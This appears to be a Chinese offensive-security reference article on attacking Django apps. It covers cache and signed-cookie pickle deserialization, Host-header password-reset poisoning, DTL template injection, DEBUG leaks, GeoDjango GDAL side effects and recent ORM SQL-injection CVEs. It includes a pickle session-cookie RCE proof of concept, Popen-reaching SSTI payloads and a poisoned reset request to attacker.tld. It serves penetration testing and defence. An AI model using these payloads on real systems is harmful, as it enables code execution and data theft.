---
attack_surface: [编码/序列化滥用, 注入类, 配置缺陷]
impact: [远程代码执行, 信息泄露, 身份伪造, 完整性破坏]
risk_level: 高
prerequisites:
  - Django 项目结构与 `settings.py`（`DEBUG`、`ALLOWED_HOSTS`、`CACHES`、`SESSION_ENGINE`、`SESSION_SERIALIZER`）
  - Python pickle 序列化与 `__reduce__` 机制
  - Django Template Language（DTL）与 Jinja2 的语法及求值差异
  - HTTP 缓存语义（`Cache-Control`、`Vary`、缓存键）
related_techniques:
  - deserialization
  - ssti
  - host-header-attacks
  - cache-poisoning
  - sql-injection
difficulty: 中级
tools:
  - badsecrets
  - curl
---

# Django — 缓存反序列化、SSTI、Host 头投毒与签名会话

> 关联文档：[Cache Poisoning & Cache Deception](../../Proxies/Cache%20Poisoning%26Cache%20Deception/README.md) · [SSTI](../../User%20input/Reflected%20Values/SSTI/README.md) · [ORM Injection](../../User%20input/Search/ORM%20Injection/README.md) · [Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md) · [Reset Forgotten Password Bypass](../../User%20input/Bypasses/Reset%20Forgotten%20Password%20Bypass/README.md) · [PDF Injection](../../Files/PDF%20Injection/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

- **这是什么**：Django 是 Python 生态中自带缓存后端、签名会话、模板引擎（DTL）、ORM 与空间查询的 Web 框架；本文覆盖的不是框架核心的单一漏洞，而是框架提供的各条信任边界——缓存条目、客户端会话、模板字符串、请求 Host、DEBUG 错误页、GeoDjango 空间查询与 ORM 查询构造——在配置或应用代码把不可信数据交给它们时的攻击面。
- **攻击链怎么走**：典型攻击链有三条——能改写 file-based cache、数据库缓存或 Redis 缓存条目的一方，可在 Django 进程读取缓存时借 `pickle` 反序列化执行代码；若会话使用 `SESSION_ENGINE = 'django.contrib.sessions.backends.signed_cookies'` 与 `PickleSerializer`，泄露 `SECRET_KEY` 即等于拿到视图执行前的反序列化原语；若用户输入被当模板串交给 DTL（`Template()`/`Engine.from_string()`/`render_to_string()`，或 `|safe`/`format_html()` 去转义），则可由 SSTI 走到 `subprocess.Popen` 执行命令。
- **本文特有的名词**：`.djcache` 派生缓存文件名、`UpdateCacheMiddleware`/`cache_page` 共享缓存、`signed_cookies`、`PickleSerializer`、DTL（Django Template Language，与 Jinja2 语法和求值行为不同）、`request.get_host()` 与 `request.META['HTTP_HOST']` 的校验差异、`QuerySet.values()`、`FilteredRelation`、`HasKey`、`rl_safe_eval`、VRT。

## 1.1 攻击面

Django 的攻击面集中在「框架替应用做了信任决定」的地方：缓存条目是否可信、会话数据是否可信、模板串是否可信、Host 是否可信、错误页给谁看、空间查询参数从哪来、ORM 名字是否由代码固定。

| 层 | 入口 / 组件 | 信任假设与失效 | 章节 |
|---|---|---|---|
| 缓存后端 | `FileBasedCache`、数据库缓存、Redis 缓存 | 缓存条目由可信写入方产生；能写条目者在读取时触发 pickle 反序列化 | 0x03 |
| 共享缓存 | `UpdateCacheMiddleware`、`cache_page` | 相同缓存键下的响应可安全复用；认证响应的 `Vary`/`Cache-Control` 处理不当时跨身份复用 | 0x03 |
| 请求 Host | `request.get_host()`、`request.META['HTTP_HOST']`、`HTTP_X_FORWARDED_HOST`、ASGI `ASGIRequest` | 只有走 `get_host()` 才校验 `ALLOWED_HOSTS`；直读 `META` 或信任转发头可注入 Host | 0x04 |
| 模板 | `Template()`、`Engine.from_string()`、`render_to_string()`、`\|safe`、`format_html()` | 模板串可信、转义开启；用户数据进模板串即被编译执行 | 0x05 |
| 会话 | `SESSION_ENGINE = 'django.contrib.sessions.backends.signed_cookies'`、`PickleSerializer` | 客户端会话即使被签名也不可信；拿到 `SECRET_KEY` 可构造 pickle | 0x06 |
| 错误页 | `DEBUG = True` 的技术 404/500 页面 | 错误页只对开发者可见；生产环境暴露 URLconf、traceback、局部变量与 settings | 0x07 |
| 空间查询 | GeoDjango spatial lookup、GDAL 驱动 | lookup 只解析可信几何；raster `str`/`dict`/`bytes` 可触发 GDAL 外连或写文件 | 0x08 |
| ORM | `values(*keys)`、`values_list(*keys)`、`annotate(**kwargs)`、`alias(**kwargs)`、`FilteredRelation` 别名、`HasKey(lhs, rhs)` | 字段名/JSON key/别名是代码常量；用户可控名字进入 `*args`/`**kwargs` 即 SQLi | 0x09 |
| 渲染器 | `floatformat`、`urlize`、`urlizetrunc`、`AdminURLFieldWidget` | 输入字节数限制能约束输出开销；数字膨胀与链接化在转换阶段放大工作量 | 0x09 |

## 1.2 分类依据

本文按「不可信数据进入哪条框架信任边界」分类，而不是按单一漏洞类型。pickle 缓存与 pickle 会话都以反序列化为根因，但入口与前置条件不同，分成 0x03 与 0x06；SSTI 与 ORM SQLi 都落在注入类，但前者是模板编译、后者是查询构造，分成 0x05 与 0x09。

| 根因 | 承载小节 | 判定对象 |
|---|---|---|
| 编码/序列化滥用 | 0x03 缓存条目、0x06 签名会话 | pickle 数据是否在视图或缓存读取路径上被反序列化 |
| 注入 | 0x05 DTL、0x09 ORM | 用户数据是否进入模板串，或查询的字段名/JSON key/别名 |
| 配置缺陷 | 0x04 Host、0x06 会话序列化器、0x07 DEBUG | 安全配置是否只覆盖了部分代码路径 |
| 缓存/代理逻辑 | 0x03 共享缓存 | 缓存键与 `Vary`/`Cache-Control` 是否区分身份 |
| 协议解析差异 | 0x04 ASGI 下划线 header | 代理与应用对 header 名的映射是否一致 |
| 资源消耗 | 0x09 渲染器 | 输出/工作量是否只受输入字节数约束 |

Host 头投毒既涉及配置缺陷也涉及认证绕过（密码重置链接可导致账户接管），本文按入口归在 0x04；缓存条目反序列化既需要写权限也需要读取路径，本文按「写入者 → 读取者」的数据流归在 0x03。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

先确认版本与部署形态，再逐条确认信任边界的配置。Django 的精确版本可用 `X-Frame-Options` 错误页、`/static/admin/css/base.css` 哈希、包元数据泄露或 debug 栈回溯指纹；版本是近年 CVE 的门控条件。

| 观察点 | 能确认什么 | 误判与限制 |
|---|---|---|
| 错误页与静态资源 | Django 与版本线索：`X-Frame-Options` 错误页、`/static/admin/css/base.css` 哈希、包元数据泄露、debug 栈回溯 | 版本可被定制错误页或代理掩盖；哈希需与已知版本比对 |
| `sessionid` 形态 | 长签名 blob → 客户端会话（`signed_cookies`）；短的 opaque key → 服务端会话存储 | Cookie 名与长度可配置，需结合配置确认 |
| 技术 404/500 页面 | `DEBUG = True`、URLconf、traceback、`Local vars`、`Request information`、`Settings` | 仅 DEBUG 开启且未自定义错误页时出现 |
| `CACHES` 配置 | `BACKEND`/`LOCATION`、缓存目录属主与权限、读取进程身份 | 需 debug 设置块、源码或部署信息 |
| Host 头行为 | 重置链接/绝对 URL 是否采用注入的 host；`SuspiciousOperation` 是否只针对 `Host` | 响应变化不等于漏洞，需确认真实命中 |
| 动态模板调用 | `Template()`/`Engine.from_string()`/`render_to_string()` 是否接收请求数据 | 源码审查项，黑盒只能探测 |
| Spatial lookup | admin changelist 或 API 是否把用户值传给 spatial lookup | 需要 staff 权限或 API 入口 |
| ORM 调用点 | `values(*keys)`、`annotate(**kwargs)`、`alias(**kwargs)`、`HasKey(lhs, rhs)` 是否接收用户可控名字 | 需源码或错误信息 |

表中的验证方式与误判面为基于机制的保守补充（基于机制推导）；单一指纹不能作为结论。

各边界的探测方式：

- **DEBUG**：用随机路径请求，并用很可能触发异常的输入（错误类型、缺失参数、畸形 JSON）观察技术 404/500 页面。
- **SSTI**：检测步骤与 `{{7*7}}` 探针见 5.1.2；DTL 的 `TemplateSyntaxError`/500 判定也在该节。
- **Host**：向密码重置端点发送同时带 `Host`、`X-Forwarded-Host`、`X-Forwarded-Proto` 的请求，观察链接/重定向是否包含注入的 host、是否只有 `Host` 触发 `SuspiciousOperation`、绝对 URL 是否来自 `request.META['HTTP_HOST']` 而非 `request.get_host()`；请求模板见 4.1.2。
- **会话**：若整个会话存客户端，`sessionid` 通常是长签名 blob，而不是服务端会话存储的短 opaque key；这是 `SECRET_KEY` 猜测、复用或泄露影响最大的场景。
- **缓存**：确认 `CACHES` 中使用的后端与 `LOCATION`；FileBasedCache 使用派生的 `.djcache` 文件名；记录缓存目录的属主、权限与读写进程身份 <sup>[8]</sup>。

## 2.2 前置条件与限制

| 技术 / 链 | 需要什么 | 不满足时 | 章节 |
|---|---|---|---|
| 缓存条目 → RCE | 应用使用 `FileBasedCache`、数据库或 Redis 缓存；攻击方能改写条目；Django 进程读取该条目 | 不能写缓存，或应用不读该键/文件 → 不成立 | 0x03 |
| 共享缓存复用 | 认证响应与另一身份落入同一缓存键；修复前版本；实际缓存命中 | 缺 header 本身不等于复用；未命中则不泄露 | 0x03 |
| Host 头投毒 | 应用用请求 host 生成绝对 URL；读取 `META['HTTP_HOST']` 或信任 `X-Forwarded-Host`；`ALLOWED_HOSTS` 未覆盖该路径 | 只走 `request.get_host()` 且 `ALLOWED_HOSTS` 生效 → 被拒 | 0x04 |
| ASGI 下划线别名 | ASGI 部署；代理删除连字符 header 但接受下划线 header | 代理拒绝下划线或应用已打补丁 → 不成立 | 0x04 |
| SSTI | 用户数据被当模板串编译（`Template()`/`Engine.from_string()`/`render_to_string()`，或 `\|safe`/`format_html()` 去转义） | 数据只作为模板变量、autoescape 开启 → 不成立 | 0x05 |
| pickle 会话 RCE | `signed_cookies` + `PickleSerializer`；知道或猜到 `SECRET_KEY` | 默认 `JSONSerializer` 或服务端会话 → 不成立 | 0x06 |
| DEBUG 泄露 | 生产环境 `DEBUG = True` | `DEBUG = False` → 技术页不出现 | 0x07 |
| GeoDjango 副作用 | 用户可控值进入 spatial lookup 的 raster `str`/`dict`；或应用直传 bytes 触发 VRT | 普通 GeoDjango 使用不隐含 bytes 路径；无 lookup 入口 → 不成立 | 0x08 |
| 近年 CVE | 部署版本落在受影响范围；用户输入影响 lookup 名、别名或 JSON key | 已修复版本，或输入只是值而非名字 → 不成立 | 0x09 |
| 渲染资源边界 | 低信任存储值或请求字段进入 `floatformat`/`urlize`/`urlizetrunc`/`AdminURLFieldWidget` | 输入字节限制不足以约束输出；需实测版本与限额 | 0x09 |

表中版本相关的判断以对应安全发布为准。

---

# 0x03 缓存层：条目反序列化与共享缓存泄露

Django 的缓存层有两条不同的攻击路径：缓存条目的反序列化（写入者 → 读取者）与共享缓存把认证响应复用给另一个身份（缓存键 → 身份）。两者都把「缓存条目可信」当作前提。

## 3.1 缓存条目操纵 → pickle 反序列化 RCE

### 3.1.1 机制

Django 的 file-based cache 以 Python `pickle` 序列化值 <sup>[23]</sup>。缓存文件被不可信用户控制时，Django 进程读取并反序列化该条目即可执行代码。把写权限当成执行路径之前，先确认应用使用哪个缓存后端、谁能改写存储条目、哪个进程读取它们 <sup>[11]</sup>。

Django 缓存存放在四种位置之一：Redis <sup>[24]</sup>、内存 <sup>[25]</sup>、文件 <sup>[26]</sup> 或数据库 <sup>[27]</sup>。Redis 服务器或数据库中的缓存最可能是攻击向量（Redis 注入与 SQL 注入），但攻击者也可能用 file-based cache 把任意写入变成 RCE。维护者已把这一点标记为非问题（non-issue）。缓存文件夹、SQL 表名与 Redis 服务器细节随实现而异。

对 FileBasedCache，查看同一 `CACHES` 条目中的 `BACKEND` 与 `LOCATION`，再检查目录的有效写/搜索权限与使用它的 Django 进程身份。可写的非 sticky 目录允许一个 Unix 用户通过重命名目录项替换另一个用户持有的 `0600` 缓存文件，即使没有修改文件内容的权限。Django 使用派生的 `.djcache` 文件名；创建任意文件名不会让应用读取它。必须定位缓存键与应用读取路径，并为跨用户提权主张建立不同的消费身份。sticky 目录或不确定的缓存配置需要更窄的人工审查 <sup>[8]</sup>。

SQLite 数据库缓存的利用有一个可复现的 HackerOne 报告 <sup>[12]</sup>。

### 3.1.2 怎么用

- 确认缓存后端：查看 `CACHES` 的 `BACKEND` 与 `LOCATION`；对 FileBasedCache 记录目录的有效写/搜索权限与 Django 进程身份。
- 把「可写」变成「可执行」需要三件事同时成立：能改写缓存条目、应用会读取该缓存键/文件、读取发生在反序列化路径上。
- 跨用户提权还要区分消费身份：一个 Unix 用户替换另一个用户持有的 `0600` 缓存文件，只有在该文件会被 Django 进程读取时才有意义。
- 检查 `.djcache` 派生文件名与缓存键的对应关系；任意文件名不会被读取。
- sticky 目录或缓存配置不确定时，按更窄的人工审查路径处理。
- SQLite 数据库缓存的可复现示例见 HackerOne 报告 <sup>[12]</sup>。

### 3.1.3 条件与失败场景

- 维护者视其为 non-issue：需要不同消费身份与可写缓存路径，单纯任意文件写入不等于 RCE。
- 创建任意文件名不会命中应用读取路径；必须知道缓存键与派生文件名。
- sticky 目录会阻止通过重命名替换目录项；缓存配置未知时不能仅凭写权限下结论。
- Redis 与数据库后端的利用分别依赖 Redis 注入与 SQL 注入；缓存键、表名与服务器细节随实现而异，完整利用链需按具体实现核对。
- 任意写入只有在被 Django 进程反序列化时才升级为代码执行。

## 3.2 共享缓存中的认证响应泄露

### 3.2.1 机制

对 `UpdateCacheMiddleware` 或 `cache_page`，检查认证请求的响应是否在同一缓存键下复用于另一个受控身份。相关修复前的 Django 版本可能缓存带 `Authorization` 的请求，却在响应未标记 `Cache-Control: public` 时省略 `Vary: Authorization`。其他受影响路径会缓存手工设置的混合大小写 `Cache-Control: Private`，或带前后空白的 `Vary: *`。要逐条单独测试这些条件；header 缺失本身不能证明跨用户复用 <sup>[17]</sup>。

还要检查设置敏感 cookie 且按 `Cookie` 变化的响应：当入站请求已带无关 cookie 时，旧版缓存处理可能存储该响应。对同一缓存键用两个受控身份比较缓存体与 `Set-Cookie`，并在报告泄露前确认实际缓存命中 <sup>[18]</sup>。

### 3.2.2 怎么用

- 逐条单独测试上述条件；缺少 `Vary: Authorization`、混合大小写 `Cache-Control: Private`、带空白的 `Vary: *` 是分开的触发面。
- 对同一缓存键用两个受控身份比较缓存体与 `Set-Cookie`；在报告泄露前确认实际缓存命中。
- 共享缓存的一般测试流程见 [Cache Poisoning & Cache Deception](../../Proxies/Cache%20Poisoning%26Cache%20Deception/README.md)；本库该专题覆盖缓存键识别、`Vary` 与非缓存键的测试方法。

### 3.2.3 条件与失败场景

- 必须存在相同缓存键与实际命中；只看到缺少 `Vary` 不等于另一个身份拿到了响应。
- 敏感 `Set-Cookie` 响应只有在缓存处理实际存储它、且后续请求命中同一键时才泄露。
- 相关修复前的版本才受影响；具体版本以对应安全发布为准。
- 混合大小写 `Cache-Control: Private` 与带空白的 `Vary: *` 是分开的触发条件，需逐条测试。

---

# 0x04 Host 头注入与密码重置投毒

Host 头是 Django 构造绝对 URL 时的隐式输入；框架只在代码走 `request.get_host()` 时校验。ASGI 部署还多出一条 header 别名解析路径。

## 4.1 Host 头与 ASGI header 别名

### 4.1.1 机制

Django 用请求 host 在多种常见模式中构造绝对 URL：密码重置邮件、规范链接、重定向、`request.build_absolute_uri()`、sitemap 生成与多租户逻辑。框架只有在代码走 `request.get_host()` 时才校验 host。因此，读取 `request.META['HTTP_HOST']` 或在自定义中间件里信任 `HTTP_X_FORWARDED_HOST` 的应用，即使配置了 `ALLOWED_HOSTS`，也会重新引入经典 Host 头投毒。

高价值落点：

- 由 `request.build_absolute_uri()` 生成的密码重置与邮件验证链接
- 包含 host 的缓存键或反向代理缓存变化
- 从 host 选择品牌、回调 URL 或存储桶的租户/白标逻辑
- 存在攻击者可控子域或过宽 cookie 域时的 CSRF 逻辑

ASGI header 别名：在受影响的 Django ASGI 部署里，`ASGIRequest` 会把 header 名中的连字符与下划线映射到同一个 `request.META` 键。若代理删除了 `X-Forwarded-Host` 但转发了 `X_Forwarded_Host`，信任 `HTTP_X_FORWARDED_HOST` 的代码仍会收到攻击者输入 <sup>[16]</sup>。

### 4.1.2 怎么用

发送带 `Host`、`X-Forwarded-Host` 与 `X-Forwarded-Proto` 的密码重置请求：

```http
POST /accounts/password/reset/ HTTP/1.1
Host: attacker.tld
X-Forwarded-Host: attacker.tld
X-Forwarded-Proto: https
```

观察：

- 重置链接、绝对重定向或预览 URL 是否包含注入的 host
- 是否只有 `Host` 触发 `SuspiciousOperation`，而 `X-Forwarded-Host` 仍到达应用代码
- 绝对 URL 是否由 `request.META['HTTP_HOST']` 构造，而不是 `request.get_host()`

Django 安全文档明确说明：伪造 Host 值可用于 CSRF、缓存投毒，以及投毒邮件中的链接；直接从 `request.META` 读取 host 会绕过 `ALLOWED_HOSTS` 保护 <sup>[5]</sup>。CSRF 限制也要记住：攻击者控制子域并能为父域设置 cookie 时，可能满足主应用的 CSRF cookie/token 检查。

ASGI 侧只在代理接受下划线且应用运行在 ASGI 下时比较 `X-Forwarded-Host` 与 `X_Forwarded_Host` 两种拼写；然后检查重定向、绝对链接或租户选择，而不是把任何响应变化都当作绕过。已打补丁的 Django 在 ASGI 请求中忽略包含下划线的 header <sup>[16]</sup>。

密码重置流程的通用测试方法见 [Reset Forgotten Password Bypass](../../User%20input/Bypasses/Reset%20Forgotten%20Password%20Bypass/README.md)；本节描述的是该流程在 Django 下的 Host 注入形态。

### 4.1.3 条件与失败场景

- `ALLOWED_HOSTS` 已配置不等于安全：直读 `META['HTTP_HOST']` 或信任 `X-Forwarded-Host` 的代码路径不受其保护。
- `SuspiciousOperation` 只针对 `Host` 触发，而 `X-Forwarded-Host` 仍可能到达应用代码。
- ASGI 下划线变体需要代理接受下划线 header；补丁后该变体被忽略。
- CSRF 路径需要攻击者控制子域并能设置父域 cookie。
- 响应变化不等于真绕过：确认注入的 host 进入重置链接、绝对重定向、预览 URL 或租户选择。

---

# 0x05 Django Template Language 注入（SSTI）

DTL 图灵完备；一旦用户数据被当作模板串渲染，SSTI 可以走到 RCE。DTL 与 Jinja2 的差异会改变检测判定与 gadget 行为。

## 5.1 DTL 注入：检测、上下文泄露与 RCE

### 5.1.1 机制

DTL 是图灵完备的。若用户提供的数据被作为模板字符串渲染（例如 `Template(user_input).render()`，或 `|safe`/`format_html()` 移除了自动转义），攻击者可能完成完整 SSTI → RCE。

上下文泄露：即使对象遍历到 `subprocess.Popen` 失败，DTL 仍会暴露作用域内对象 <sup>[8]</sup>。`QuerySet.values()` 会把行强制转换成字典，绕过 `__str__`，暴露查询集返回的全部字段。这在直接 Python 执行被过滤时仍然有效 <sup>[4][8]</sup>。

自动化模式：认证后获取 CSRF token，把带标记前缀的 payload 存入任意持久化字段（如用户名/个人简介），再请求渲染该字段的视图（`/likes/<id>` 这类 AJAX 端点很常见）。解析稳定属性（如 `title="..."`）取回渲染结果并迭代 payload <sup>[8]</sup>。

### 5.1.2 怎么用

检测与利用步骤：

1. 查找 `Template()` / `Engine.from_string()` / `render_to_string()` 的动态调用，确认其中包含**任何**未经净化的请求数据。
2. 发送基于时间或算术的 payload：

   ```django
   {{7*7}}
   ```

   若渲染输出包含 `49`，说明输入已被模板引擎编译。
3. DTL **不是** Jinja2：算术/循环 payload 经常会抛 `TemplateSyntaxError`/500，但这仍然证明发生了求值 <sup>[8]</sup>。像 `${{<%[%'"}}%` 这样的 polyglot 适合做崩溃或渲染探针。

RCE 被挡时仍可读取上下文：

```django
{{ request }}               {# confirm SSTI #}
{{ request.META }}           {# leak Gunicorn/UWSGI headers, cookies, proxy info #}
{{ users }}                  {# QuerySet in the context? #}
{{ users.0 }}                {# first row #}
{{ users.values }}           {# dumps dicts of every column (email/flags/plaintext passwords if stored) #}
```

`QuerySet.values()` 绕过 `__str__`，暴露查询集返回的全部字段 <sup>[4][8]</sup>。

对象图到 RCE：Django 阻止直接访问 `__import__`，但 Python 对象图可达：

```django
{{''.__class__.mro()[1].__subclasses__()}}
```

找到 `subprocess.Popen` 的索引（约 400–500，取决于 Python 构建），执行任意命令：

```django
{{''.__class__.mro()[1].__subclasses__()[438]('id',shell=True,stdout=-1).communicate()[0]}}
```

更稳的通用 gadget 是遍历到 `cls.__name__ == 'Popen'`。

### 5.1.3 条件与失败场景

- 需要用户数据进入模板串；数据只作为模板变量且 autoescape 开启时不成立。
- DTL 不是 Jinja2：算术/循环载荷可能以 `TemplateSyntaxError`/500 结束，但这不等于没有求值；反之，500 也可能来自语法错误而非求值。
- `subprocess.Popen` 的索引随 Python 构建变化（约 400–500）；硬编码索引可能失败，遍历 `cls.__name__` 更稳。
- RCE 被挡时仍可泄露上下文；`values()` 依赖目标 QuerySet 在上下文中。
- 同一 gadget 也适用于 Debug Toolbar 或 Django-CMS 这类错误处理用户输入的模板渲染功能。
- Django 阻止直接 `__import__`，但对象图路径仍可达。

## 5.2 关联：ReportLab/xhtml2pdf PDF 导出 RCE

### 5.2.1 机制

基于 Django 的应用常集成 xhtml2pdf/ReportLab，把视图导出为 PDF。当用户可控 HTML 进入 PDF 生成时，`rl_safe_eval` 可能对三重括号 `[[[ ... ]]]` 内的表达式求值，从而启用代码执行（CVE-2023-33733）<sup>[3]</sup>。

### 5.2.2 怎么用

本库尚无该 CVE 的专文；0xdf 的 HTB University 实战文给出可复用的 `[[[...]]]` payload 与利用过程<sup>[3]</sup>。本库 [PDF Injection](../../Files/PDF%20Injection/README.md) 专题的 RCE 路径汇总也列出该 CVE，可用于确认引擎与攻击面位置；该页把三重括号写作 `{{{ ... }}}`，实际 payload 以 0xdf 文的 `[[[ ... ]]]` 为准。

受影响版本：ReportLab ≤ 3.6.12；修复版本 3.6.13（2023-04-27 发布）<sup>[28]</sup>。

### 5.2.3 条件与失败场景

- 需要用户 HTML 流入 PDF 生成，并进入 `rl_safe_eval` 的求值路径；不是所有 Django PDF 导出都受影响。
- CVE-2023-33733 的版本范围与缓解以安全公告和专文为准。

---

# 0x06 Pickle 签名会话 Cookie RCE

签名只保证完整性，不保证内容安全。若会话序列化器是 pickle，视图执行前的 unsign + unpickle 就是 RCE 原语。

## 6.1 `signed_cookies` + `PickleSerializer`

### 6.1.1 机制

若应用使用 `SESSION_ENGINE = 'django.contrib.sessions.backends.signed_cookies'` 与 `SESSION_SERIALIZER = 'django.contrib.sessions.serializers.PickleSerializer'`（或任何反序列化 pickle 的自定义序列化器），Django 会在视图代码运行前对攻击者控制的会话数据执行 unsign + unpickle。此配置下，泄露的 `SECRET_KEY` 立即成为 RCE 原语。

利用前提：

- 服务端使用 signed-cookie 会话后端（`django.contrib.sessions.backends.signed_cookies`）。
- 服务端使用 `PickleSerializer`。
- 攻击者知道或能猜到 `settings.SECRET_KEY`（通过 GitHub、`.env`、错误页等泄露）。

侦察：若整个会话存客户端，`sessionid` cookie 通常是长签名 blob，而不是服务端会话存储的短 opaque key。这正是 `SECRET_KEY` 猜测、复用或泄露影响最大的场景。

### 6.1.2 怎么用

`badsecrets` 可以针对已知或弱 secret 测试 Django 签名 cookie <sup>[9][10]</sup>：

```bash
pip install badsecrets
badsecrets --url https://target.tld/
badsecrets '<sessionid_cookie_value>'
```

这在批量扫描出厂硬编码或教程 `SECRET_KEY` 的设备时特别有用，也适用于从 LFI、debug 页面或公开仓库恢复 settings 文件之后。

PoC：

```python
#!/usr/bin/env python3
from django.contrib.sessions.serializers import PickleSerializer
from django.core import signing
import os, base64

class RCE(object):
    def __reduce__(self):
        return (os.system, ("id > /tmp/pwned",))

mal = signing.dumps(RCE(), key=b'SECRET_KEY_HERE', serializer=PickleSerializer)
print(f"sessionid={mal}")
```

发送生成的 cookie，payload 以 WSGI worker 的权限运行。

pickle 的 `__reduce__` 机制与通用利用见 [Deserialization](../../User%20input/Structured%20objects/Deserialization/README.md)。

### 6.1.3 条件与失败场景

- 三条件缺一不可：signed-cookie 后端、`PickleSerializer`、知道或猜到 `SECRET_KEY`。
- 默认 `JSONSerializer` 下，即使签名密钥泄露也不能借 pickle 执行代码；Django 官方签名/会话文档明确推荐 JSON，因为 JSON 序列化即使密钥暴露也能阻止基于 pickle 的代码执行 <sup>[6][7]</sup>。
- 若会话存服务端（短 opaque `sessionid`），客户端 cookie 不是 pickle 载体。
- 轮换 `SECRET_KEY`/`SECRET_KEY_FALLBACKS` 可以缩短泄露窗口。
- `SESSION_COOKIE_HTTPONLY` 是相邻加固，不阻止 pickle 反序列化，只降低会话 cookie 被脚本读取的影响（基于机制推导）。

---

# 0x07 DEBUG 模式错误页泄露

`DEBUG = True` 会把开发者的调试信息直接交给任何能触发错误的人。

## 7.1 `DEBUG = True` 的技术 404/500

### 7.1.1 机制

Django 文档说绝不要在生产环境运行 `DEBUG = True`。调试错误页会显示文件路径、配置与其他服务器细节 <sup>[13]</sup>。用随机路径请求，并用很可能触发异常的输入（错误类型、缺失参数、畸形 JSON）探测。

技术 404 页面包含 `Using the URLconf defined in <module>, Django tried these URL patterns, in this order:` 与 `because you have DEBUG = True in your Django settings file`。页面列出 Django 为该请求考虑过的 URL 模式，可暴露 admin、API 或 debug 路由 <sup>[14]</sup>。

技术 500 页面显示 traceback、源码行与每帧的 `Local vars`；还显示 `Request information` 块（`GET`、`POST`、`FILES`、`COOKIES`、`META`）与命名 settings 模块的 `Settings` 块 <sup>[14]</sup>。

### 7.1.2 怎么用

触发方式与观察点：

- 请求不存在的路径，检查是否出现技术 404 及其 URLconf 列表。
- 向接受结构化输入的端点发送错误类型、缺失参数或畸形 JSON，检查技术 500 的 traceback、`Local vars`、`Request information` 与 `Settings`。
- 看脱敏边界：文档说名称包含 `API`、`KEY`、`PASS`、`SECRET`、`SIGNATURE` 或 `TOKEN`（部分匹配）的 settings 会被隐藏。当前 `django/views/debug.py` 还隐藏 `AUTH` 与 `HTTP_COOKIE`，并对 `request.META` 键应用同一规则 <sup>[13][15]</sup>。其他值可能仍然可见，包括名称不匹配脱敏模式的 settings。
- `SafeExceptionReporterFilter.is_active()` 仅在 `DEBUG` 为 `False` 时返回 `True`。`DEBUG = True` 时，标记了 `@sensitive_variables` 或 `@sensitive_post_parameters` 的值**不会**被脱敏；帧局部变量与 POST body（包括提交的密码）会在 500 页明文出现 <sup>[15]</sup>。

### 7.1.3 条件与失败场景

- 仅 `DEBUG = True` 时出现；生产 `DEBUG = False` 不显示。
- 脱敏只覆盖名称命中模式的 settings 与部分 `META` 键；其他值可能仍可见。
- `@sensitive_*` 在 `DEBUG = True` 下不生效，提交的密码等 POST body 与帧局部变量会明文出现。
- 自定义错误页、反向代理或 WAF 可能移除特征；单凭页面文案可能误判。

---

# 0x08 GeoDjango 空间查询的 raster 输入

GeoDjango 把用户可控值交给 GDAL 时，问题从「查询返回什么」变成「驱动做了什么」：外连请求或写文件。

## 8.1 Spatial lookup 与 GDAL 副作用

### 8.1.1 机制

在 GeoDjango 应用中，追踪用户可控值进入空间字段的 spatial lookup。接受 raster `str` 或 `dict` 的 lookup 会把它交给 GDAL，驱动的行为可能是外连请求或写文件；公告原文指出，写文件在部分驱动下可进一步导致 RCE<sup>[19]</sup>。

admin changelist 是入口之一，面向对已注册 spatial model 有 view 权限的 staff；自定义 API 只有在把输入传给该 lookup 时才是入口。用受控的带外端点或无害文件产物区分「解析成功」与「观察到副作用」<sup>[19]</sup>。

另一条 `bytes` 路径可把引用外部 raster 源的 VRT 文档交给 GDAL，导致外连请求。该变体要求应用把攻击者可控 bytes 直接传给 spatial lookup；普通 GeoDjango 使用不隐含此路径 <sup>[20]</sup>。

### 8.1.2 怎么用

- 确认 spatial model 与暴露的 lookup；检查 admin changelist、API 参数到 lookup 的数据流。
- 布置带外端点或可观察的无害文件产物；用正常几何与恶意 raster 值对照，确认副作用来自 GDAL 解析而非其它组件。
- 对 `bytes` 路径，确认应用是否接受原始 bytes 并直接传给 lookup；普通字段绑定不构成该条件。

### 8.1.3 条件与失败场景

- 需要 lookup 接受 raster `str`/`dict` 且用户可控；或应用直传 bytes 触发 VRT。
- admin 入口需要 staff 的 view 权限；普通匿名用户不成立。
- 自定义 API 只有在把输入传给 lookup 时才成立；普通 GeoDjango 使用不隐含 bytes 路径。
- 没有观察到 OOB 或文件产物时，解析成功不等于利用成功。

---

# 0x09 近年高影响 CVE 与渲染资源边界

这一章把两类近年公告放在一起：Django 查询与日志处理中的注入类缺陷，以及渲染器的资源边界。前者是版本门控的测试提示，后者是源码审计方法。

## 9.1 近年 Django 漏洞

### 9.1.1 机制

近期 Django SQLi 修复持续落在开发者假设「ORM == safe」的地方：把攻击者可控的字段名、JSON key 或别名传入 `*args`/`**kwargs`。

- **CVE-2025-48432** – 未转义 `request.path` 导致的日志注入（2025-06-04 修复）。攻击者可将换行/ANSI 转义序列偷运进应用日志，污染下游日志摄入或分析终端。补丁级别 ≥ 4.2.22 / 5.1.10 / 5.2.2。<sup>[1]</sup>
- **CVE-2025-57833** – `FilteredRelation` 列别名的 SQL 注入（2025-09-03 修复；补丁级别 ≥ 4.2.24 / 5.1.12 / 5.2.6）。危险模式：攻击者可控的字典展开进入 `QuerySet.annotate()` / `QuerySet.alias()` 关键字参数<sup>[2]</sup>。
- **CVE-2024-42005** – `JSONField` 上 `QuerySet.values()` / `values_list()` 的 SQL 注入（2024-08-06 修复；补丁级别 ≥ 4.2.15 / 5.0.8）。危险模式：攻击者可控 JSON key 到达 `values(*user_keys)` 或 `values_list(*user_keys)`<sup>[21]</sup>。
- **CVE-2024-53908** – Oracle 上直接使用 `HasKey(lhs, rhs)` 的 SQL 注入（2024-12-04 修复；补丁级别 ≥ 4.2.17 / 5.0.10 / 5.1.4）。常见 `field__has_key='x'` 语法不受影响；风险是手工构造 lookup 对象且 `lhs` 不可信<sup>[22]</sup>。

### 9.1.2 怎么用

- 始终先指纹精确框架版本（`X-Frame-Options` 错误页、`/static/admin/css/base.css` 哈希、包元数据泄露或 debug 栈回溯），再测试用户输入影响 lookup 名或别名名的受影响调用点。
- 危险模式搜索：`values(*user_keys)`、`values_list(*user_keys)`、`annotate(**user_input)`、`alias(**user_input)`、`FilteredRelation` 别名构造、`HasKey(lhs, rhs)` 的不可信 `lhs`。
- 测试输入应落在名字、别名或 JSON key 上，而不是普通值位置；普通值通常由参数化处理。
